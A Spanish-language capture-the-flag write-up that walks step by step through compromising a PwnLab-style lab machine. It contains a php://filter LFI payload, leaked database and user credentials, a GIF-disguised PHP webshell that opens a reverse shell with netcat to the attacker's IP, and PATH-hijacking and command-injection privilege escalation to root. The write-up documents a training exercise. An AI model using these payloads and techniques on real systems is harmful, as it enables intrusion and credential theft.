# Write Up

## Componentes del grupo

Asier Percaz Angos
Javier Rubio Padilla

## Guia de solución de la máquina


### Enumeración inicial y analisis de la web

En esta máquina, lo primero que vemos es que tiene abiertos los puertos 8080 (mapeado al 80) y el 3306 (el puerto por defecto de MariaDB, lo que nos indica que tiene una base de datos corriendo).

Lo primero que hacemos es acceder a la web con la URL http://localhost:8080, aquí vemos una página para subir y compartir archivos en la intranet.

Ahora, enumeramos los distintos directorios de la web. Esto se puede hacer con herramientas como nikto con el comando `nikto -host localhost:8080`, o con 
un script que vaya probando directorios comunes.
Al hacerlo, encontramos directorios interesantes como */uploads* y archivos como *login.php* o *config.php* entre otros. Me centro en estos dos, ya que 
pueden tener contraseñas de conexión hardcodeadas.

Para acceder a estos pruebo distintos ataques LFI, y el que me da resultado es `http://localhost:8080/?page=php://filter/convert.base64-encode/resource=` seguido
del archivo. Esta técnica se basa en que php tiene unos wrappers que permiten hacer cosas como leer archivos en base64, o leer archivos comprimidos. En este 
caso, al hacer esto me muestra en pantalla el base64 del archivo:
***PD9waHANCiRzZXJ2ZXIJICA9ICJsb2NhbGhvc3QiOw0KJHVzZXJuYW1lID0gInJvb3QiOw0KJHBhc3N3b3JkID0gIkg0dSVRSl9IOTkiOw0KJGRhdGFiYXNlID0gIlVzZXJzIjsNCj8+***

Al decodificarlo mediante
 `echo 'PD9waHANCiRzZXJ2ZXIJICA9ICJsb2NhbGhvc3QiOw0KJHVzZXJuYW1lID0gInJvb3QiOw0KJHBhc3N3b3JkID0gIkg0dSVRSl9IOTkiOw0KJGRhdGFiYXNlID0gIlVzZXJzIjsNCj8+' | base64 -d`, 
obtenemos el siguiente código PHP:

```
<?php
    $server	  = "localhost";
    $username = "root";
    $password = "H4u%QJ_H99";
    $database = "Users";
?>
```

### Acceso a la base de datos y obtención de usuarios
Vemos que tenemos credenciales para la base de datos, con usuario ***root*** y la contraseña ***H4u%QJ_H99***.
Con esto, podemos intentar conectarnos a la base de datos MariaDB que tenemos en el puerto 3306. Usamos el comando `mariadb -u root -p -h 127.0.0.1 -P 3306` y cuando nos pida la contraseña, introducimos la que henos encontrado.

Al conectarnos, podemos listar las bases de datos con `SHOW DATABASES;` y vemos que hay una llamada *Users*.
Entramos en ella con `USE Users;` y listamos las tablas con `SHOW TABLES;`. Vemos que hay una tabla llamada *users*.
Listamos su contenido con `SELECT * FROM users;` y nos devuelve: 

```
| user   | pass               |
|--------|--------------------|
| kent   | Sld6WHVCSkpOeQ==   |
| mike   | U0lmZHNURW42SQ==   |
| kane   | aVN2NVltMkdSbw==   |
```

Vemos que hay tres usuarios con sus contraseñas en base64. Decodificándolas obtenemos:
kent:JWzXuBJJNy
mike:SIfdsTEn6I
kane:iSv5Ym2GRo

Nos conectamos a la web con algun usuario y contraseña.

### Subida de archivos y explotación

Una vez aquí, vemos que la página de upload nos permite subir archivos. Con la técnica de antes vemos que el código de *upload.php* es el siguiente:

```
<?php
session_start();
if (!isset($_SESSION['user'])) { die('You must be log in.'); }
?>
<html>
	<body>
		<form action='' method='post' enctype='multipart/form-data'>
			<input type='file' name='file' id='file' />
			<input type='submit' name='submit' value='Upload'/>
		</form>
	</body>
</html>
<?php 
if(isset($_POST['submit'])) {
	if ($_FILES['file']['error'] <= 0) {
		$filename  = $_FILES['file']['name'];
		$filetype  = $_FILES['file']['type'];
		$uploaddir = 'upload/';
		$file_ext  = strrchr($filename, '.');
		$imageinfo = getimagesize($_FILES['file']['tmp_name']);
		$whitelist = array(".jpg",".jpeg",".gif",".png"); 

		if (!(in_array($file_ext, $whitelist))) {
			die('Not allowed extension, please upload images only.');
		}

		if(strpos($filetype,'image') === false) {
			die('Error 001');
		}

		if($imageinfo['mime'] != 'image/gif' && $imageinfo['mime'] != 'image/jpeg' && $imageinfo['mime'] != 'image/jpg'&& $imageinfo['mime'] != 'image/png') {
			die('Error 002');
		}

		if(substr_count($filetype, '/')>1){
			die('Error 003');
		}

		$uploadfile = $uploaddir . md5(basename($_FILES['file']['name'])).$file_ext;

		if (move_uploaded_file($_FILES['file']['tmp_name'], $uploadfile)) {
			echo "<img src=\"".$uploadfile."\"><br />";
		} else {
			die('Error 4');
		}
	}
}

?>
```


Vemos que hay varias comprobaciones para asegurarse de que el archivo subido es válido, además de renombrarlo a un hash md5 del nombre del archivo para 
evitar que sea ejecutable.

A pesar de esto, en el código de *index.php* encontramos lo siguiente: 

```
<?php
    // Multilingual. Not implemented yet.
    // setcookie("lang","en.lang.php");
    if (isset($_COOKIE['lang'])) {
        include("lang/" . $_COOKIE['lang']);
    }
    // Not implemented yet.
?>
<html>
    <head>
        <title>PwnLab Intranet Image Hosting</title>
    </head>
    <body>
        <center>
            <img src="images/pwnlab.png"><br />
            [ <a href="/">Home</a> ] [ <a href="?page=login">Login</a> ] [ <a href="?page=upload">Upload</a> ]
            <hr/><br/>
            <?php
                if (isset($_GET['page'])) {
                    include($_GET['page'] . ".php");
                } else {
                    echo "Use this server to upload and share image files inside the intranet";
                }
            ?>
        </center>
    </body>
</html>
```
Vemos una parte a medio hacer de multilenguaje, que incluye archivos según la cookie *lang*. Esto nos permite hacer un LFI para incluir archivos que no deberíamos.

Para ello creamos un archivo .gif con el siguiente contenido:

```
GIF89a;
<?php
    passthru('nc -e /bin/sh <nuestra IP> <puerto a elegir>');
?>
```
Lo subimos a la web y al analizar la petición vemos que se ha renombrado a *upload/d62f967c078b1048e2a8e71183c151c4.gif*.
Ahora, en la consola del navegador creamos la cookie *lang* mediante el comando `document.cookie = "lang=../upload/d62f967c078b1048e2a8e71183c151c4.gif";`. Hacemos en
una termina `nc -lvnp <puerto a elegir>` para escuchar la conexión. En la web refrescamos la página y obtenemos una shell inversa.

### Acceso al sistema y escalada de privilegios entre usuarios
Ahora, para conseguir una shell más estable, explotamos python3. Ejecutamos `python3 -c 'import pty;pty.spawn("/bin/bash")'` y ya tenemos una shell más cómoda.
Vemos que somos el usuario www-data. Listamos los archivos del home de los usuarios y vemos que hay uno nuevo y los mismos que estaban en la base de datos:
```
john  kane  kent  mike
```

Probamos a ver si alguno tiene la contraseña como la de la base de datos y vemos que *kane* sí. Hacemos `su kane` e introducimos la contraseña *iSv5Ym2GRo* y 
ya somos el usuario *kane*.

Ahora, en el directorio home de *kane* vemos un programa llamado msgmike. Probamos a hacerle ingeniería inversa con `strings msgmike`, y encontramos algo interesante:
```
system
setresuid
.
.
.
cat /home/mike/msg.txt
```
También vemos que el programa tiene el bit SUID activado con `ls -l msgmike` y que es de mike:
```
-rwsr-xr-x 1 mike mike 16008 Dec 16 18:40 msgmike
```

Con esto, vemos que el programa ejecuta un comando *cat* para leer un archivo llamado *msg.txt* en el home de *mike*, pero no especifica la ruta completa, por lo que
es vulnerable a un ataque de path hijacking.

Para esto, creamos un archivo */tmp/cat* con `/bin/bash` en su interior y le damos permisos de ejecución con `chmod +x /tmp/cat`. Tras esto, editamos la variable
 de entorno *PATH* para que busque primero en /tmp con `export PATH=/tmp:$PATH`.

Ahora, ejecutamos el programa `./msgmike` y obtenemos una shell como *mike*.

### Escalada a root y obtención de la flag de root

Ahora, ya como *mike*, podemos ver en su home el archivo *msg.txt* que el programa intentaba leer y un programa llamado *msg2root*. Volvemos a hacer ingeniería inversa
con `strings msg2root` y encontramos lo siguiente:
```
setresuid
Message for root: 
...
/bin/echo %s >> /root/messages.txt
```
También vemos que este programa tiene el bit SUID activado y es de root: 
```
-rwsr-xr-x 1 root root 16264 Dec 16 18:42 msg2root
```

Con todo esto, vemos que es vulnerable a inyección de formato, ya que usa un *echo* para escribir en un archivo de root sin sanitizar la entrada. Lo ejecutamos y cuando
nos pide el mensaje, introducimos `HAS SIDO HACKEADO; /bin/bash; echo ""`. Esto nos abre una shell como root.

Cambiamos al directorio /root y leemos la flag con `cat root.txt`, completando así el reto.
